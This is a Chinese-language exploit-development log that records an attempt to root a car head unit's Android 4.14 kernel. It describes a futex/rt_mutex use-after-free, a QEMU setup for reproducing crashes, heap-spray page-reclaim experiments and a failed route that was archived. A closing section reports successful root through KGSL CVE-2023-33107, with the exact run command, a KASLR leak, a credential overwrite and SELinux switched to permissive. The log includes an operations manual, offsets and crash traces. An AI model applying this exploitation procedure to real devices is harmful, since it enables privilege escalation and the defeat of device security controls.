- `__rt_mutex_start_proxy_lock` / `rt_mutex_start_proxy_lock`：ret != 0 时调用 `remove_waiter` ✅
- `remove_waiter`：清的是 `current`（SP_EL0）的 `pi_blocked_on`，并 `rb_erase_cached` ✅（漏洞模式）
- `rt_mutex_cleanup_proxy_lock`：`owner == current` 时跳过 `remove_waiter` ✅
- `futex_requeue`：`task` 取自 futex_q+0x10（`this->task`），不是 current ✅
- `rt_mutex_adjust_prio_chain`：含 `top_waiter` 的 `BUG_ON`（`brk #0x800` ×8）✅
- `__sched_setscheduler`：`pi=true` 路径调用 `rt_mutex_adjust_prio` ✅

**新增关键发现**：`remove_waiter` 开头对 `lock->waiters.rb_leftmost` 无 NULL 检查：

```
ldr x22,[x0,#0x10]   ; rb_leftmost
ldr x8,[x22,#0x38]   ; top->lock  ← rb_leftmost==NULL 时访问 0x38
```

这解释了旧时序下“W 已被 rollback 摘掉、cleanup 再调 remove_waiter”的 panic（NULL 解引用）。

**结论**：没有 vendor 偏离；panic 来自内核自身的 BUG_ON/NULL 解引用，不是魔改。

### QEMU 准备

- 静态 exploit：`/tmp/p2b_static`（2.2 MB，statically linked）
- init：`qemu/init.c` → 挂 proc/sys/tmpfs/configfs，按 /proc/misc 创建 `/dev/ashmem`，再 exec exploit
- initramfs：`qemu/initramfs.cpio.gz`（1.8 MB，newc 格式）
- 内核无 PL011/8250/virtio，QEMU 下**没有串口输出**，计划用 `-s -S` + lldb 连 gdbstub，
  在 `panic`/`die` 下断点抓 backtrace
- QEMU 瓶装包下载中（约 113 MB 时仍在下载），装好后即可启动

---

## 20. QEMU 仿真进展（2026-12-11 晚）

### 环境

- QEMU 11.1.4（Homebrew 安装）
- 启动参数：`-M virt,secure=on -cpu cortex-a72 -smp 4 -m 2048 -kernel qemu/Image_qemu -initrd qemu/initramfs.cpio.gz -append "rdinit=/init nokaslr panic_on_oops=1" -s -S -no-reboot -display none`
- 调试器：lldb + QEMU gdbstub（`gdb-remote 1234`），`nokaslr` 保证符号地址正确

### 遇到的问题与解决

1. **原版 Image 无法启动**：`is_scm_armv8` 执行 `smc #0`（Qualcomm SCM），
   QEMU 下触发 undefined instruction：
   ```
   die <- force_signal_inject <- do_undefinstr <- el1_undef
   faulting PC = 0xffffff80085c8438 (is_scm_armv8, smc #0)
   LR = 0xffffff80085c851c (__scm_call2)
   ```
2. **绕过**：复制一份 `qemu/Image_qemu`，把 `is_scm_armv8` 开头改成
   `mov w0,#0; ret`（文件偏移 0x5483f0），并加 `secure=on` 让其余 `smc` 走 QEMU 的 PSCI。
3. 修改后内核成功启动到 `kernel_init`（initramfs 的 /init 入口）。

### 限制

- 内核没有 PL011/8250/virtio，QEMU 下**没有串口输出**；
  唯一可观测手段是 lldb 断点（`die` / `panic`）与内存读取
- TCG 仿真很慢，启动到 init 需要数分钟

### 当前状态

- 已启动长时间后台会话：lldb 保持连接，断点 `kernel_init` / `die` / `panic`，
  让 initramfs 里的静态 exploit 运行，等待 panic 时抓 backtrace
- initramfs 的 init 会挂 proc/sys/tmpfs/configfs，并按 `/proc/misc` 创建 `/dev/ashmem`

---

## 21. QEMU 可观测性打通（2026-12-11 深夜）

### 方法：DTB 里加 ramoops，物理内存读日志

- 用 `qemu-system-aarch64 -M virt,secure=on,dumpdtb=/tmp/virt.dtb ...` 导出 DTB
- 用 dtc 反编译，加入 reserved-memory 节点：
  ```
  ramoops@50000000 { compatible = "ramoops";
      reg = <0x0 0x50000000 0x0 0x200000>;
      record-size = <0x20000>; console-size = <0x100000>; };
  ```
- 重新编译为 `qemu/virt_ramoops.dtb`，启动时 `-dtb` 指定
- 内核 `CONFIG_PSTORE_RAM=y` + `CONFIG_PSTORE_CONSOLE=y` → printk 写入该区域
- **读取**：lldb 连 gdbstub，先发 `Qqemu.PhyMemMode:1`（物理内存模式），
  再 `memory read --outfile` 读 `0x50000000`

注意：lldb 的 `memory read --outfile` 输出的是十六进制文本而不是原始字节，
需要按行解析回二进制。

### 首次拿到 exploit 在 QEMU 内的日志

```
P2B start pid=1 uid=0 euid=0
P2B layout kimage=ffffff8008080000 ...
KernelSnitch found mm with sz=0x370 addr=ffffffc0022f1050
slide child context route=pselect pid=5698 ... attr=kernel enforce=unreadable
slide attempt 1 failed n=0 status=6
```

- `status=6` = SIGABRT：子进程在 `slide child context` 之后、线程日志之前被 abort
- 位置对应 `slide_child_leak_stext()` 里的 `pthread_create` / 线程内 `pin_to_core`
- 最可能原因：**QEMU 只给了 4 个 vCPU，而 exploit 按 trinket 的 8 核做 CPU pinning**，
  `sched_setaffinity` 对 core≥4 返回 EINVAL → SYSCHK → abort

### 修正

改用 `-smp 8` 重新启动（匹配 trinket 的 8 核），继续观察 ramoops。

---

## 22. QEMU 抓到 chain 的真实 oops（2026-12-11 深夜）

### 环境修好后，exploit 在 QEMU 里完整走通触发时序

```
slide waiter enter
slide waiter pinned core ok
slide waiter pre-requeue-wait
slide requeue#1 done errno=35            ← EDEADLK 回滚
slide owner chain lock ret=-1 errno=110  ← owner 超时释放
slide requeue#2 done errno=0 released=1  ← 第二次 requeue 成功
slide waiter post-requeue-wait           ← T2 成功路径返回
```

### 随后内核 oops（ramoops 完整捕获）

```
Unable to handle kernel read from unreadable memory at virtual address 00000038
Exception class = DABT (current EL), IL = 32 bits
Internal error: Oops: 96000005 [#1] PREEMPT SMP
Process exploit (pid: 5696)
pc : rt_mutex_adjust_prio_chain+0x2e8/0x820
lr : rt_mutex_adjust_prio_chain+0x220/0x820
Call trace:
 rt_mutex_adjust_prio_chain+0x2e8
 rt_mutex_adjust_pi+0x9c
 __sched_setscheduler+0x89c
 do_sched_setscheduler+0xe0
 SyS_sched_setscheduler+0x10
Code: ... f9400b1b (f9401f68)      ← ldr x8,[x27,#0x38]，x27=0
```

### 解读

- 故障指令是 `rt_mutex_top_waiter()` 内联的 `ldr x8,[x27,#0x38]`（`x27` = top waiter = NULL）
- 即 **lock->waiters.rb_leftmost == NULL**，`rt_mutex_top_waiter()` 返回 NULL 后解引用 0x38
- 这证明 chain 用的 lock **不是我们的 fake_lock**（fake_lock 的 rb_leftmost 被设成 fake_w0，非空），
  而是 **真实的 pi_mutex**（rollback 之后 waiters 树为空）
- 结论：**`rt_sigreturn` 的 stamp 没有落到 chain 读取的那个 waiter 上**

### 下一步（明确）

在 QEMU 里下断点 `rt_mutex_adjust_prio_chain`，读：
- `task->pi_blocked_on`（waiter 的真实地址）
- 该地址内容（task/lock/prio）
- T2 的内核栈顶（vmalloc 区）与 waiter 的偏移

据此修正 stamp 的目标偏移（当前假设 S0-0x190），再重跑 QEMU 验证。

---

## 23. QEMU 深挖：stamp 命中，但 fake_lock 页没被回收（2026-12-12 凌晨）

### 关键验证：stamp 确实命中了 waiter

在 QEMU 里于 `rt_mutex_adjust_prio_chain` 入口读 `task->pi_blocked_on`：

| 偏移 | 值 | 判定 |
|---|---|---|
| +0x00 | `ffffffc002d18c28` | E1 的 `boot_id − 8` ✅ |
| +0x10 | `ffffffc03eb913a0` | `fake_w0` ✅ |
| +0x30 | `ffffffc00221c800` | `SLIDE_INIT_TASK` ✅ |
| +0x38 | `ffffffc03eb904d0` | `fake_lock` ✅（= x3 next_lock） |
| +0x40 | `0x82` (130) | `FAKE_WAITER_PRIO` ✅ |

→ **UAF 触发、stamp 几何（S0−0x1c0 附近）都正确**。

### 真正的剩余问题：fake_lock 所在页没有我们的 payload

- 2GB RAM：KernelSnitch 泄漏的 mm 地址超出 RAM（如 offset 0xec82e8e0 > 2G）→ 页未映射 → translation fault
- 8GB RAM（与车机一致）+ 32KB 发送：页已映射，但整页为 0，且 `_raw_spin_trylock` 写入时报
  **write to read-only** → `top_waiter` 读到 NULL（0x38）或写失败

即：`base = leaked & ~(ORDER3_SIZE-1)` 这一页没有被我们的 skb 回收。

### 已修的一个具体 bug

`clone_leak_child()` 没有 `pin_to_core(CORE)`（`clone_child()` 有）。
leak 子进程退出时 mm_struct 页会落到它所在 CPU 的 pcp 链表，
而回收在主线程的 CORE 上 → 永远拿不到那一页。

已补上 `pin_to_core(CORE)` 并重新编译（真机版 `p2b_pin`）。

### 真机状态

- 推了 `p2b_pin` 并运行（带 bootid_watch）；运行后设备 panic 重启
- **重启后设备一直离线**（ping 不通、adb `Host is down`），已等待 10+ 分钟
- 需要人工检查车机（重新上电 / 看是否卡在启动）

### 下一步

1. 车机恢复后：读 `bootid_seen.txt` 与 `/data/local/tmp/p2b.log`，看 pin 修复后 boot_id 是否被改写
2. 继续 QEMU 回收调试：在 payload 里放唯一 magic，用 QEMU monitor `pmemsave` 扫描物理内存，
   确认 skb 实际落在哪、分配大小与偏移，再修回收

---

## 24. QEMU 复现结论与完整操作手册（2026-12-12 凌晨）

### 24.1 已复现的部分（与真机一致）

在 QEMU（同一 `Image_20240807`，SCM 补丁版）中完整复现：

1. **UAF 触发时序**（真机日志同款）：
   ```
   slide waiter pre-requeue-wait
   slide requeue#1 done errno=35        (EDEADLK 回滚)
   slide owner chain lock ret=-1 errno=110
   slide requeue#2 done errno=0 released=1
   slide waiter post-requeue-wait
   ```
2. **stamp 命中 waiter**（在 `rt_mutex_adjust_prio_chain` 入口读
   `task->pi_blocked_on`）：
   ```
   +0x00 ffffffc002d18c28   (boot_id-8)
   +0x10 ffffffc03eb913a0   (fake_w0)
   +0x30 ffffffc00221c800   (SLIDE_INIT_TASK)
   +0x38 ffffffc03eb904d0   (fake_lock)
   +0x40 0x82 (130)         (FAKE_WAITER_PRIO)
   ```
3. **崩溃与真机同型**：
   ```
   Unable to handle kernel read from unreadable memory at virtual address 00000038
   pc : rt_mutex_adjust_prio_chain+0x2e8/0x820
   Code: ... f9400b1b (f9401f68)   ← ldr x8,[x27,#0x38], x27=0
   ```

### 24.2 尚未复现的部分：fake_lock 页回收

`prepare_good_kernel_page()` 返回的 `base`（= KernelSnitch 泄漏的 mm_struct 所在
order-3 页）**没有被我们的 skb payload 回收**。

用唯一 magic（`0x1122334455667788`，写在 `LOCK_OFF+0x300`）扫描 8GB 物理内存：

| 实验 | base phys | magic 落点 | base 页内容 |
|---|---|---|---|
| 8GB, 64KB send | 0x144960000 | 0x232... 一带（RAM 顶部） | 全 0 |
| 8GB, 64KB + 5GB hog | 0x156040000 | 0xed... | 8 字节非零，无 magic |
| 8GB, 32KB send + 5GB hog | 0xa1608000 | 0xed... | 全 0 |
| 8GB, 32KB + 6.5GB hog | 0x1892c8000 | 0x8c8...（~2.2GB） | 8 字节非零，无 magic |

结论：payload 确实被分配并存在于 RAM（每页 `+0x7d0` 处有 magic），
但**从未落在 `base` 页**。buddy 分配器在空闲内存充足时取的是别的页；
加大内存压力只能把分配区间上下移动，仍不命中 base。

### 24.3 对成因的判断

- `base` 页在 spray 时是全 0，说明它已被释放（并可能被 zero-on-free 清零），
  但我们 32KB（order-3）的 skb 分配没有拿到它
- 可能原因：
  1. order-3 页释放走 buddy 的 free_list（不经 pcp），链表顺序导致我们的页排在后面
  2. mm slab 页可能被合并成更高 order，或仍留在 slab 的 per-cpu 缓存
  3. KernelSnitch 在 QEMU 下可能给出**假阳性** mm 地址（base 页的 8 字节非零像 freelist）
- 另外：64KB 的 skb 是 order-4 分配，结构上就拿不到 order-3 的 mm 页

### 24.4 QEMU 操作手册（已验证可用）

**启动**：
```bash
qemu-system-aarch64 -M virt,secure=on -cpu cortex-a72 -smp 8 -m 8192 \
  -kernel qemu/Image_qemu -dtb qemu/virt_ramoops.dtb \
  -initrd qemu/initramfs.cpio.gz \
  -append "rdinit=/init nokaslr panic_on_oops=1" \
  -display none -no-reboot -s -monitor unix:/tmp/qemu-mon,server,nowait
```

- `qemu/Image_qemu`：原 Image 的 `is_scm_armv8` 补丁版（偏移 0x5483f0 改成
  `mov w0,#0; ret`），否则 SMC 未定义指令导致启动失败
- `qemu/virt_ramoops.dtb`：在 virt DTB 中加了 reserved-memory ramoops 节点
  （phys 0x50000000，2MB，console 1MB），内核 `CONFIG_PSTORE_RAM=y` 会捕获 printk
- initramfs 的 init 会挂 proc/sys/tmpfs/configfs，创建 `/dev/ashmem`、
  `/dev/kmsg`、`/dev/urandom` 等，并把 stdout/stderr 重定向到 /dev/kmsg

**读日志**（QEMU monitor，命令必须以 `\r` 结尾，文件名要加双引号）：
```
pmemsave 0x50000000 0x200000 "/tmp/ro.bin"
```
然后解析 hexdump/直接按文本提取。

**读物理内存任意地址**：同上 `pmemsave`；或 lldb + `Qqemu.PhyMemMode:1` +
`memory read --binary --force --outfile ... <phys> <phys+size>`

**调试窗口**：QEMU_DEBUG 编译的 exploit 在 spray 后 `sleep(300)`，
可用 `pmemsave` 扫描 RAM 验证 payload 落点。

### 24.5 真机状态

- 最后一次真机运行（`p2b_pin`，含 leak-child pin 修复）后设备重启，之后一直离线
  （ping 不通、adb `Host is down`），需要人工检查
- 待设备恢复：读 `/data/local/tmp/bootid_seen.txt` 判断 boot_id 是否被改写，
  即 pin 修复后真机回收是否成功

### 24.6 下一步

1. 真机恢复后先验证 pin 修复效果（boot_id 是否变化）
2. 若真机也失败：优先在真机上调整 spray（设备有真实内存压力，QEMU 空闲内存太多）
3. QEMU 侧若要继续：需要更精确的页回收手段（如用 `msg_msg`/pipe 页替代 mm 页，
   或让 KernelSnitch 直接泄漏可控对象地址）

---

## 25. QEMU 回收实验的最终结论（2026-12-12 01:45）

### 追加实验

| 实验 | 结果 |
|---|---|
| 32KB + 6.5GB hog | base=0x1892c8000，base 页无 magic；magic 在 0x8c8…（~2.2GB） |
| 32KB + 7.5GB hog + 64 sends + 8MB sndbuf | guest 直接 OOM/panic（QEMU 退出） |

### 结论

- **buddy 分配是 FIFO**（`__free_one_page` 把页加到 `free_list` 尾部，
  `__rmqueue_smallest` 从头部取），刚释放的 mm 页排在尾部，
  少量 order-3 分配根本走不到它
- 加大内存压力可以把分配区间移动，但**始终没有命中 base 页**；
  压到 7.5GB 时 guest OOM，PID 1（exploit）被杀 → panic
- 64KB 的 skb 是 order-4 分配，结构上就拿不到 order-3 的 mm 页
- **QEMU 里无法用这套 spray 稳定复现“payload 落在 base 页”**

### 对真机的意义

真机是 Android 系统，内存压力大、order-3 空闲链表短，
`__free_one_page` 后紧随的 32KB skb 分配更可能拿到刚释放的页。
因此：
- 真机优先
- 真机二进制采用 **32KB send（order-3）+ 16 sends + 8MB sndbuf + leak-child pin**

### 已准备的产物

- 真机版 `port/exploit/p2b_leak`（PIE，Makefile.p2b 构建）
- QEMU 版 `qemu/exploit`（静态，QEMU_DEBUG：5GB hog + 300s 调试窗口）
- 完整操作手册见 §24.4

---

## 26. 归档总结（2026-12-12 12:00，用户决定先归档）

### 26.1 当前最终状态

| 项 | 状态 |
|---|---|
| 漏洞确认（4.14.117 GhostLock） | ✅ 源码 + 反汇编 + 真机行为 |
| UAF 触发时序 | ✅ 真机 + QEMU 双验证 |
| `rt_sigreturn` stamp 命中 waiter | ✅ QEMU 实测字段逐项核对 |
| fake_lock 页回收 | ❌ 未成功（真机 15+ 次、QEMU 多组参数均失败） |
| 完整 root | ❌ 未达成 |
| 车机 | ✅ 归档时在线（<device-ip>:5555） |

### 26.2 真机 30 次自动化结果（部分受并发干扰）

- 干净批次（单实例）：5/5 全部 `boot_id` 未变
- 之前受并发干扰的记录：约 10 次，同样全部未变
- 覆盖参数：32K/64K 发送、4/16/64/128 次、1MB/8MB sndbuf
- 结论：**方案 1 在这台车机上的 p 接近 0**

### 26.3 方案 2（泄漏可后写页）的可行性结论

读 `src/kernelsnitch/kernelsnitch.h` 后确认：

```
// increase the hash bucket of futex_hash(ks->inc_futex[id], current->mm_struct)
```

- KernelSnitch 的碰撞基于 **`current->mm_struct` 的地址**
- 只能泄漏 **mm_struct 地址**，不能泄漏 shmem/memfd/pipe 数据页
- mm_struct 内容不可写（brk/arg_start 只能写用户地址；pgd/owner 是内核指针但不可控）
- pipe 阶段的 “sk_buff page leak” 实际也是先泄漏 mm 地址再回收 mm 页

=> **方案 2 的原始设想不可行**

### 26.4 归档时的新线索（未验证）

回收失败可能不只是 buddy FIFO：

- mm_struct 用 `mm_cachep`（SLUB）
- SLUB 释放对象后，空 slab 页可能留在 **per-cpu partial 链表**，未还给 buddy
- 只要页还在 SLUB，skb 分配永远拿不到它

可尝试：
1. 放大 `MM_PARTIALS` / prep/spray ctx 数量，逼 SLUB 把空 slab 刷回 buddy
2. 泄漏前反复 fork/exit 大量进程搅动 mm_cachep
3. 再执行原有 skb 回收

### 26.5 归档产物清单

| 文件 | 说明 |
|---|---|
| `PROGRESS.md` | 完整进展、复现证据、QEMU 手册、失败路径、结论 |
| `port/STATIC_AUDIT.md` | 设备内核 8 个关键函数的逐条反汇编审计 |
| `port/STAMPING_ANALYSIS.md` | 栈占位原语几何推导 |
| `port/status` 系列 | 过程记录 |
| `qemu/` | SCM 补丁内核、ramoops DTB、静态 exploit、initramfs |
| `port/exploit/` | 真机 exploit 源码 + 多个参数变体 |
| `autotest*.sh/.log` | 真机自动化脚本与结果 |

### 26.6 恢复工作的入口

1. 读 §24 的 QEMU 操作手册，可在不碰车机的情况下复现触发/崩溃
2. 按 §26.4 的 SLUB 线索继续回收实验（真机每批 ≤5 次）
3. 真机版二进制：`port/exploit/p2b_leak`（32KB/16/8MB + leak-child pin）
4. 参数变体已推到车机 `/data/local/tmp/p2b_*`，可直接跑

### 26.7 一句话总结

漏洞路径、触发时序、stamp 原语都已打通并有真机/QEMU 双重证据；
唯一剩下的是“让伪造的 fake_lock 页落到已知地址”这一步，
现有 KernelSnitch 泄漏原语和 mm 页回收方式都无法稳定做到，
需要新的页泄漏/回收手段。

---

## 27. 新路线：KGSL CVE-2023-33107（2026-12-23 离线评估 → 2026-12-24 真机成功）

参考 13 控制器（同 trinket / Android 10 / `4.14.117-perf`）的公开实现：
<https://github.com/hesenrun/byd-13-temp-root-research>

离线静态结论：本机 15 控制器镜像（`2024-08-07`）两处修复均缺失
（`kgsl_iommu_set_svm_region` 无回绕检查；`arm_lpae_map_sg` 忽略
`arm_lpae_init_pte` 的 `-EEXIST` 仍 `ms.num_pte++`）；14 个 KGSL/IOMMU 函数与
13 控制器 100% 归一化一致；`.config` 只差 4 个无关项。

已按本机符号替换并编译 `kgsl33107/kgsl_root_15ctrl`。

**2026-12-24 真机结果（`<device-ip>:5555`，`_b` 槽）**：
`kgsl_probe` 通过；`KGSL_PREPRESS_MB=2048 KGSL_PRESSURE_MB=0 KGSL_SELINUX_MODE=page /data/local/tmp/kgsl_root_15ctrl 20 10`
第一轮 `RACE_WON`，16000 子进程，`KASLR_LEAK slide=0x240000000`、
`INIT_CRED_SWITCH_CONFIRMED`、`ROOT_STAGE uid_result=0`、
`KERNEL_PHYS_BASE_FOUND base=0x40080000`、`SELINUX_ENFORCING_WRITE value_after=0`、
`ROOT_DAEMON_READY`；`su -c id` → `uid=0(root) ... context=u:r:kernel:s0`，
`getenforce` → `Permissive`。

完整日志：`kgsl33107/run_15ctrl_1.txt`、`kgsl33107/verify_success.txt`。
详情与符号对照表见 [`KGSL_CVE-2023-33107.md`](KGSL_CVE-2023-33107.md)；未打通的 GhostLock / LSPrivilege 等历史路线归档见 [`FAILED_ROUTES.md`](FAILED_ROUTES.md)。
